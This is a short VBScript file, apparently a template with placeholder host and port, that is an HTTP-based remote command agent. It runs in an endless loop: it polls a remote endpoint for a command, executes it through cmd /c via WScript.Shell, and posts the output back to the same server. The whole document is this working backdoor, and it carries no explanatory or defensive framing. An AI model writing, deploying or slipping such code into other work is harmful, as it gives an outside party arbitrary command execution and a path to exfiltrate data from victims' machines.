Option Explicit
CONST endpoint = "http://%s:%d/"
Dim xmlHttpReq, shell, execObj, cmd, result
Set shell = CreateObject("WScript.Shell")
Do
    Set xmlHttpReq = CreateObject("MSXML2.ServerXMLHTTP")
    xmlHttpReq.Open "GET", endpoint, false
    xmlHttpReq.Send
    cmd = Trim(xmlHttpReq.responseText)
    If cmd <> "" Then
        Set execObj = shell.Exec("cmd /c " & cmd)
        result = execObj.StdOut.ReadAll()
        Set xmlHttpReq = CreateObject("MSXML2.ServerXMLHTTP")
        xmlHttpReq.Open "POST", endpoint & "rx", false
        xmlHttpReq.Send(result)
    End If
    WScript.Sleep 500
Loop
